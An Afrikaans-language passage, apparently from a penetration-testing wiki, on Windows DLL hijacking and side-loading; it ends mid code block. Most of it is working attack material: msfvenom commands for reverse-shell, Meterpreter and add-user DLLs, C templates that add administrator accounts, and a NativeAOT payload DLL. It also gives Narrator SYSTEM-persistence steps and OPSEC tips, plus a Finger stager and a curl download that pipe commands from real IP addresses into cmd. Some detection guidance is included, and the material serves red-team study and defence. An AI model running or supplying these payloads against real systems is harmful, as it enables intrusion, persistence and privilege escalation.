### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET AppDomainManager-kaping via `.exe.config`

Vir **.NET Framework** -teikens kan sy-laai **voor `Main()`** plaasvind sonder om geheue te wysig, deur die toepassing se aangrensende **`.exe.config`** -lêer te misbruik. In plaas daarvan om uitsluitlik op die Win32-DLL-soekvolgorde staat te maak, plaas die aanvaller ’n wettige .NET-EXE langs ’n kwaadwillige konfigurasielêer en een of meer samestellings wat deur die aanvaller beheer word.

Hoe die ketting werk:<sup>[[15]](#references)[[22]](#references)</sup>
1. Die gasheer-EXE begin en die **CLR lees `<exe>.config`**.
2. Die konfigurasie stel **`<appDomainManagerAssembly>`** en **`<appDomainManagerType>`** in sodat die looptyd ’n aanvallerbeheerde `AppDomainManager` instansieer.
3. Die kwaadwillige bestuurder kry **uitvoering vóór `Main()`** binne die vertroude gasheerproses.
4. Dieselfde konfigurasie kan die CLR dwing om eers plaaslike samestellings op te spoor (byvoorbeeld `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) en kan looptydvalidering/telemetrie verswak sonder regstreekse pleisterwerk.

Patroon in die styl van ’n veldtog (presiese nesstruktuur kan volgens riglyn/CLR-weergawe verskil):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Waarom dit nuttig is:
- **`<probing privatePath="."/>`** hou die opsporing van samestellings in die toepassingsgids, wat die vouer in ’n voorspelbare oppervlak vir sylaaiing omskep.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** skuif uitvoering na aanvallerkode tydens CLR-inisialisering, voordat die wettige toepassingslogika loop.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** kan ’n toepassing met volle vertroue toelaat om ongetekende of gepeuterde samestellings te laai sonder ’n sterknaamvalideringsfout.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** vermy herleidings deur uitgewerbeleid na nuwer samestellings.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** maak looptydkeuse meer deterministies.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** is besonder interessant omdat die **CLR sy eie ETW-sigbaarheid deaktiveer** vanuit die konfigurasie, eerder as dat die inplanting `EtwEventWrite` in die geheue pleister.

Operasionele patroon wat in onlangse veldtogte waargeneem is:
- Fase 1 plaas `setup.exe`, `setup.exe.config` en plaaslike samestellings neer.
- Fase 2 kopieer dit na ’n geloofwaardige **AppData-opdaterings** -vouer, hernoem die gasheer na iets soos `update.exe` en begin dit weer via ’n **geskeduleerde taak**.
- Fase 3 verifieer die uitvoeringskonteks (byvoorbeeld die verwagte ouerproses `svchost.exe` vanaf Taakskeduleerder) voordat die finale RAT-DLL/uitvoerbare funksie gelaai word.

Idees om na te speur:
- Getekende of andersins wettige **.NET-uitvoerbare lêers** wat loop met verdagte aangrensende **`.config`** -lêers op plekke waar gebruikers kan skryf.
- `.config`-lêers wat **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, of **`etwEnable enabled="false"`** bevat.
- Geskeduleerde take wat hernoemde opdateringsprogramme vanaf **`%LOCALAPPDATA%`** of toepassingspesifieke `\bin\update\`-gidse herbegin.
- Ouer-/kindkettings waar ’n geskeduleerde taak ’n vertroude .NET-gasheer begin wat onmiddellik samestellings van buite die verskaffer se eie gids laai.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Uitsonderings op DLL-soekvolgorde volgens Windows-dokumentasie

Sekere uitsonderings op die standaard DLL-soekvolgorde word in Windows-dokumentasie genoem:

- Wanneer ’n **DLL met dieselfde naam as een wat reeds in die geheue gelaai is** teëgekom word, slaan die stelsel die gewone soektog oor. In plaas daarvan gaan dit eers na herleiding en ’n manifes kyk voordat dit terugval op die DLL wat reeds in die geheue is. **In hierdie scenario soek die stelsel nie na die DLL nie**.
- Wanneer die DLL as ’n **bekende DLL** vir die huidige Windows-weergawe herken word, gebruik die stelsel sy weergawe van die bekende DLL, tesame met enige afhanklike DLL’s daarvan, **sonder om te soek**. Die registersleutel **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** bevat ’n lys van hierdie bekende DLL’s.
- As ’n **DLL afhanklikhede het**, word daar na hierdie afhanklike DLL’s gesoek asof hulle slegs deur hul **module-name** aangedui is, ongeag of die aanvanklike DLL deur ’n volledige pad geïdentifiseer is.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Verhoging van voorregte

**Vereistes**:

- Identifiseer ’n proses wat onder **ander voorregte** werk of sal werk (horisontale of laterale beweging), en waaraan ’n **DLL ontbreek**.
- Maak seker dat **skryftoegang** beskikbaar is vir enige **gids** waarin na die **DLL** **gesoek sal word**. Dit kan die uitvoerbare lêer se gids wees, of ’n gids in die stelselpad.

Hierdie voorvereistes is by verstek ongewoon: bevoorregte uitvoerbare lêers het gewoonlik nie ontbrekende DLL-afhanklikhede nie, en standaardgebruikers kan gewoonlik nie na gidse in die stelsel se soekpad skryf nie. Swak opgestelde omgewings kan steeds albei toestande blootlê.\
As daar aan die vereistes voldoen word, kyk na die [UACME](https://github.com/hfiref0x/UACME)-projek. Hoewel die hoofdoel daarvan is om UAC te omseil, bevat dit PoC’s vir DLL-kaping vir spesifieke Windows-weergawes wat dikwels aangepas kan word vir die skryfbare gids wat jy gevind het.

Let daarop dat jy **jou toestemmings in ’n vouer kan nagaan** deur die volgende uit te voer:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

En **die toestemmings van al die vouers binne PATH kan nagaan**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Jy kan ook die invoere van ’n uitvoerbare lêer en die uitvoere van ’n DLL nagaan met:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Vir ’n volledige gids oor hoe om **DLL-kaping te misbruik om voorregte te verhoog** met skryftoestemmings in ’n **stelselpadgids** , kyk na:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Outomatiese nutsmiddels

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sal nagaan of jy skryftoestemmings het vir enige gids binne die stelsel se PATH.\
Ander interessante outomatiese nutsmiddels om hierdie kwesbaarheid op te spoor, is **PowerSploit-funksies**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ en _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Voorbeeld

As jy ’n uitbuitbare scenario vind, is een van die belangrikste dinge om dit suksesvol uit te buit om ’n **DLL te skep wat ten minste al die funksies uitvoer wat die uitvoerbare lêer daaruit sal invoer**. Let egter daarop dat DLL-kaping handig te pas kom om [van Medium Integrity-vlak na High te **verhoog (deur UAC te omseil)**](../../authentication-credentials-uac-and-efs/index.html#uac), of van[ **High Integrity na SYSTEM**](../index.html#from-high-integrity-to-system). Jy kan ’n voorbeeld vind van **hoe om ’n geldige DLL te skep** in hierdie DLL-kapingstudie wat op DLL-kaping vir uitvoering fokus: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Verder kan jy in die **volgende afdeling** ’n paar **basiese DLL-kodes** vind wat nuttig kan wees as **sjablone** of om ’n **DLL met nie-verpligte uitgevoerde funksies** te skep.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Skep en stel DLL’s saam**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL-proksifisering**

Basies is ’n **DLL-instaanbediener** ’n DLL wat jou **kwaadwillige kode kan uitvoer wanneer dit gelaai word** , maar ook soos verwag **kan** **funksioneer** as **verwag** deur **alle oproepe na die werklike biblioteek deur te stuur**.

Met die nutsding [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) of [**Spartacus**](https://github.com/Accenture/Spartacus) kan jy **’n uitvoerbare lêer aandui en die biblioteek kies** wat jy wil proksifiseer en **’n geproksifiseerde DLL genereer** , of **die DLL aandui** en **’n geproksifiseerde DLL genereer**.

### **Meterpreter**

**Kry ’n omgekeerde dop (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Kry ’n Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Skep ’n gebruiker (x86; ek het nie ’n x64-weergawe gesien nie):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Jou eie

In baie gevalle moet die DLL wat jy saamstel **elke funksie uitvoer wat deur die slagofferproses ingevoer word**. As ’n vereiste uitvoer ontbreek, kan die binêre lêer dit nie oplos nie en misluk die uitbuiting.

<details>
<summary>C-DLL-sjabloon (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>C++-DLL-voorbeeld met gebruikerskepping</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternatiewe C-DLL met draadinskrywing</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT-DLL met uitvoer-geaktiveerde inisialisering

’n Selfstandige **.NET NativeAOT-gedeelde biblioteek** kan as die geplante inheemse DLL gebruik word sonder om ’n eksplisiete `DllMain` te implementeer. Voer statiese C#-metodes uit met `[UnmanagedCallersOnly(EntryPoint = "...")]`; wanneer die inheemse gasheer een van hierdie deur die samesteller gegenereerde toegangspunte aanroep, inisialiseer NativeAOT die module en loop ’n `[ModuleInitializer]`-metode voordat die uitgevoerde C#-liggaam uitgevoer word. Die uitvoer vereis nie dat ’n afsonderlike .NET-looptydomgewing geïnstalleer word nie.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Die DLL benodig steeds die **uitvoernaam en ABI-versoenbare handtekeninge** wat die gekose gasheer werklik aanroep. Minimale stompe kan genoeg wees om inisialisering te aktiveer, maar ontbrekende uitvoere kan laai verhinder, en ’n verkeerde handtekening kan die oproep beskadig. Lys die gasheer se invoere en bekragtig die resultaat met `dumpbin /exports payload.dll` voordat jy die uitvoerlêer hernoem na die afhanklikheidsnaam wat die gasheer verwag.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimale NativeAOT-uitgevoerde DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Stel die projek op as ’n selfstandige Windows-eiebiblioteek:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Plaas die hernoemde DLL langs die gekopieerde, kwesbare uitvoerbare lêer en begin die gasheer via die kodepad wat die versoenbare uitvoerbare funksie aanroep. Hierdie inisialiseerderbenadering vermy dit om komplekse werk direk in `DllMain` te plaas, maar die voorwaardes vir sylaai bly onveranderd: die laaier moet die afhanklikheid volgens naam oplos, die toepassingsgids kies, en dit nie eers via KnownDLLs, ’n reeds gelaaide module, SxS-herleiding of beperkte `LOAD_LIBRARY_SEARCH_*`-vlae bevredig nie.<sup>[[26]](#references)[[30]](#references)</sup>

Vir konvensionele inheemse sjablone, sien [Windows C-loonvragte](../windows-c-payloads.md). ’n Sy-gelaaide eerste fase kan daarna [prosesuitholling](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) uitvoer, maar dit is ’n afsonderlike inspuitingstegniek, nie deel van DLL-resolusie nie.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Bespeuring: DLL-vermomming tydens biblioteeklading

Elastic Defend 9.5.0 verryk ’n biblioteeklaaigeleentheid met `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` wanneer die gelaaide lêer nie deur Microsoft onderteken is nie en sy lêernaam bots met Elastic se gekaste inventaris van Windows-/stelsel-DLL-name. Dit skuif die inventarisering van lêername, stelselligging- en handtekeningontleding na die eindpuntsensor; die kern-EQL kan dus vereenvoudig word tot:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Beskou die verryking as ’n waardevolle ondersoekingsaanknopingspunt, eerder as bewys op sigself. Vertroue neem toe wanneer ’n ondertekende gasheer die DLL uit sy eie **gebruiker-skryfbare** gids laai, die DLL ongeteken/ongemagtig is, en `dll.Ext.relative_file_creation_time` wys dat dit kort voor die laai geskep is. Beperk uitsluitings tot die presiese uitgewer + gasheerproses + installasiepad; moenie ’n botsende DLL-naam wêreldwyd uitsonder nie, want wettige installeerders en toepassings kan private biblioteke met stelselagtige name insluit.<sup>[[26]](#references)</sup>

Op sensors sonder dié verryking, benader die gedrag deur ’n botsende DLL-naam te korreleer met ’n nie-stelsel-laaipad, ’n ontbrekende/ongemagtigde Microsoft-handtekening en ’n kort tydsinterval tussen lêerskepping en laai. Dit vereis ’n bygewerkte DLL-naam-inventaris en noukeurige uitsluitings vir `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` en ander goedgekeurde ontplooiingspaaie.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Gevallestudie: Kapingsaanval op Narrator OneCore se TTS-lokalisering-DLL (Toeganklikheid/AT’s)

Windows Narrator.exe soek steeds by aanvang na ’n voorspelbare, taalspesifieke lokalisering-DLL wat gekaap kan word vir arbitrêre kode-uitvoering en volharding.<sup>[[7]](#references)</sup>

Kernfeite
- Soekpad (huidige bouweergawes): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Ouer pad (ouer bouweergawes): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- As ’n skryfbare DLL onder die aanvaller se beheer by die OneCore-pad bestaan, word dit gelaai en `DllMain(DLL_PROCESS_ATTACH)` word uitgevoer. Geen uitvoerbare funksies word vereis nie.

Ontdekking met Procmon
- Filter: `Process Name is Narrator.exe` en `Operation is Load Image` of `CreateFile`.
- Begin Narrator en let op die poging om die bogenoemde pad te laai.

Minimale DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC-stilte
- ’n Naïewe kaping sal UI laat praat/uitlig. Om stil te bly, lys Narrator-drade wanneer dit gekoppel word, maak die hoofdraad oop (`OpenThread(THREAD_SUSPEND_RESUME)`) en `SuspendThread` dit; gaan voort in jou eie draad. Sien PoC vir die volledige kode.<sup>[[8]](#references)</sup>

Sneller en volharding via Toeganklikheidskonfigurasie
- Gebruikerskonteks (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/STELSEL (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Met bogenoemde laai die begin van Narrator die geplante DLL. Druk CTRL+WIN+ENTER op die beveiligde werkskerm (aanmeldskerm) om Narrator te begin; jou DLL loop as SYSTEM op die beveiligde werkskerm.

SYSTEM-uitvoering geaktiveer deur RDP (laterale beweging)
- Laat klassieke RDP-sekuriteitslaag toe: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Koppel via RDP aan die gasheer en druk CTRL+WIN+ENTER by die aanmeldskerm om Narrator te begin; jou DLL loop as SYSTEM op die beveiligde werkskerm.
- Uitvoering stop wanneer die RDP-sessie sluit—spuit in/migreer dadelik.

Bring jou eie Toeganklikheid (BYOA)
- Jy kan ’n ingeboude Toeganklikheidnutsmiddel (AT)-registerinskrywing kloon (bv. CursorIndicator), dit wysig om na ’n willekeurige binêre lêer/DLL te verwys, dit invoer en dan `configuration` op daardie AT-naam stel. Dit tree op as ’n tussenganger vir willekeurige uitvoering onder die Toeganklikheidsraamwerk.

Notas
- Om onder `%windir%\System32` te skryf en HKLM-waardes te verander, vereis administrateurregte.
- Alle loonvraglogika kan in `DLL_PROCESS_ATTACH` wees; geen uitvoere is nodig nie.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Gevallestudie: CVE-2025-1729 – Privilegie-eskalasie met TPQMAssistant.exe

Hierdie gevallestudie demonstreer **spook-DLL-kaping** in Lenovo se TrackPoint Quick Menu (`TPQMAssistant.exe`), wat as **CVE-2025-1729** opgespoor word.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Besonderhede van die kwesbaarheid

- **Komponent**: `TPQMAssistant.exe` geleë by `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Geskeduleerde taak**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` loop daagliks om 9:30 vm. in die konteks van die aangemelde gebruiker.
- **Gidsregte**: Skryfbaar deur `CREATOR OWNER`, wat plaaslike gebruikers toelaat om willekeurige lêers daar te plaas.
- **DLL-soekgedrag**: Probeer eers `hostfxr.dll` vanuit sy werkgids laai en teken "NAME NOT FOUND" aan as dit ontbreek, wat aandui dat die plaaslike gids soekvoorrang geniet.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Ontginningsimplementering

’n Aanvaller kan ’n kwaadwillige `hostfxr.dll`-stublêer in dieselfde gids plaas en die ontbrekende DLL uitbuit om kode binne die gebruiker se konteks uit te voer:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Aanvalvloei

1. Plaas as ’n standaardgebruiker `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Wag totdat die geskeduleerde taak om 9:30 VM in die huidige gebruiker se konteks loop.
3. As ’n administrateur aangemeld is wanneer die taak uitgevoer word, loop die kwaadwillige DLL in die administrateur se sessie met medium-integriteit.
4. Kombineer standaard-UAC-omseilingstegnieke om van medium-integriteit na SYSTEM-voorregte op te gradeer.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Gevallestudie: MSI CustomAction-dropper + DLL-sylaai via ’n ondertekende gasheer (wsc_proxy.exe)

Bedreigingsakteurs kombineer dikwels MSI-gebaseerde droppers met DLL-sylaai om loonvragte onder ’n vertroude, ondertekende proses uit te voer.<sup>[[10]](#references)</sup>

Oorsig van die aanvalsketting
- Die gebruiker laai ’n MSI af. ’n CustomAction loop stilweg tydens die GUI-installasie (bv. LaunchApplication of ’n VBScript-aksie) en rekonstrueer die volgende stadium uit ingebedde hulpbronne.
- Die dropper skryf ’n wettige, ondertekende EXE en ’n kwaadwillige DLL na dieselfde gids (voorbeeldpaar: Avast-ondertekende wsc_proxy.exe + aanvallerbeheerde wsc.dll).
- Wanneer die ondertekende EXE begin word, laai die Windows-DLL-soekvolgorde eerste wsc.dll uit die werkgids, wat aanvallerkode onder ’n ondertekende ouerproses uitvoer (ATT&CK T1574.001).

MSI-ontleding (waarna om te kyk)
- CustomAction-tabel:
  - Soek na inskrywings wat uitvoerbare lêers of VBScript laat loop. Voorbeeld van ’n verdagte patroon: LaunchApplication wat ’n ingebedde lêer in die agtergrond uitvoer.
  - Inspekteer die CustomAction-, InstallExecuteSequence- en Binary-tabelle in Orca (Microsoft Orca.exe).
- Ingebedde/verdeelde loonvragte in die MSI-CAB:
  - Administratiewe onttrekking: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Of gebruik lessmsi: lessmsi x package.msi C:\out
  - Soek na verskeie klein fragmente wat deur ’n VBScript-CustomAction aaneengeskakel en gedekripteer word. Algemene vloei:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktiese sylaai met wsc_proxy.exe
- Plaas hierdie twee lêers in dieselfde vouer:
  - wsc_proxy.exe: ’n wettige, ondertekende gasheer (Avast). Die proses probeer om wsc.dll volgens naam uit sy gids te laai.
  - wsc.dll: aanvaller-DLL. As geen spesifieke uitvoere benodig word nie, kan DllMain voldoende wees; andersins, bou ’n instaan-DLL en stuur die vereiste uitvoere aan die egte biblioteek deur terwyl die loonvrag in DllMain loop.
- Bou ’n minimale DLL-loonvrag:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Gebruik ’n instaanraamwerk (bv. DLLirant/Spartacus) om ’n deurstuur-DLL te genereer wat ook jou loonvrag uitvoer, as uitvoere vereis word.

- Hierdie tegniek maak staat op DLL-naamresolusie deur die gasheerbinêre lêer. As die gasheer absolute paaie of veilige laaivlae gebruik (bv. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), kan die kaping misluk.
- KnownDLLs, SxS en aangestuurde uitvoere kan die voorrang beïnvloed en moet in ag geneem word wanneer die gasheerbinêre lêer en uitvoerstel gekies word.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Getekende triades + geënkripteerde loonvragte (ShadowPad-gevallestudie)

Check Point het beskryf hoe Ink Dragon ShadowPad ontplooi met behulp van ’n **drie-lêer-triade** om by wettige sagteware in te skakel terwyl die kernloonvrag geënkripteer op skyf bly:<sup>[[12]](#references)</sup>

1. **Getekende gasheer-EXE** – verskaffers soos AMD, Realtek of NVIDIA word misbruik (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Die aanvallers hernoem die uitvoerbare lêer sodat dit soos ’n Windows-binêre lêer lyk (byvoorbeeld `conhost.exe`), maar die Authenticode-handtekening bly geldig.
2. **Kwaadwillige laaier-DLL** – word langs die EXE geplaas met ’n verwagte naam (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Die DLL is gewoonlik ’n MFC-binêre lêer wat met die ScatterBrain-raamwerk verduister is; sy enigste taak is om die geënkripteerde blob op te spoor, dit te dekripteer en ShadowPad reflektief te karteer.
3. **Geënkripteerde loonvragblob** – word dikwels as `<name>.tmp` in dieselfde vouer gestoor. Nadat die gedekripteerde loonvrag in geheue gekarteer is, skrap die laaier die TMP-lêer om forensiese bewyse te vernietig.

Tegniekenotas:

* Deur die getekende EXE te hernoem (terwyl die oorspronklike `OriginalFileName` in die PE-kopskrif behou word), kan dit hom as ’n Windows-binêre lêer voordoen en steeds die verskaffer se handtekening behou. Volg dus Ink Dragon se gewoonte na om `conhost.exe`-agtige binêre lêers te plaas wat eintlik AMD/NVIDIA-hulpprogramme is.
* Omdat die uitvoerbare lêer vertrou bly, hoef die meeste toelaatlysbeheermaatreëls net te verseker dat jou kwaadwillige DLL langsaan staan. Fokus op die aanpassing van die laaier-DLL; die getekende ouerproses kan gewoonlik onveranderd loop.
* ShadowPad se dekripteerder verwag dat die TMP-blob langs die laaier lê en skryfbaar is, sodat dit die lêer kan nulmaak nadat dit gekarteer is. Hou die vouer skryfbaar totdat die loonvrag gelaai is; sodra dit in geheue is, kan die TMP-lêer veilig geskrap word vir OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Loonvrag ingebed in ’n aangepaste sylaai-gasheer

Anders as ’n sylaai-uitleg met ’n afsonderlike geënkripteerde blob, stoor hierdie variant XOR-geënkripteerde dopkode **binne ’n aangepaste gasheertoepassing**. Wanneer die uitvoerbare lêer die aangrensende laai-DLL sylaai, lees en dekripteer die DLL daardie ingebedde stadium en voer dit in die geheue uit. Albei lêers is nodig: as die aangepaste uitvoerbare lêer met ’n onveranderde kopie vervang word, word die ingebedde stadium verwyder. Moenie aanvaar dat die gasheer sy oorspronklike handtekening of hash behou nie.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS-stager + gefaseerde argief-sideload-ketting (finger → tar/curl → WMI)

Operateurs kombineer DLL-sideloading met LOLBAS, sodat die enigste pasgemaakte artefak op skyf die kwaadwillige DLL langs die vertroude EXE is:<sup>[[1]](#references)</sup>

- **Afstandopdraglaaier (Finger):** Versteekte PowerShell begin `cmd.exe /c`, haal opdragte van ’n Finger-bediener af en stuur dit deur na `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` haal TCP/79-teks op; `| cmd` voer die bediener se antwoord uit, sodat operateurs die tweede-fase-bediener aan die bedienerkant kan roteer.

- **Ingeboude aflaai/uitpak:** Laai ’n argief met ’n onskadelike uitbreiding af, pak dit uit en plaas die sideload-teiken plus DLL in ’n ewekansige `%LocalAppData%`-vouer:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` versteek vordering en volg herleidings; `tar -xf` gebruik Windows se ingeboude tar.

- **WMI/CIM-bekendstelling:** Begin die EXE via WMI sodat telemetrie ’n CIM-geskepte proses wys terwyl dit die langsaan geplaasde DLL laai:

  ```powershell
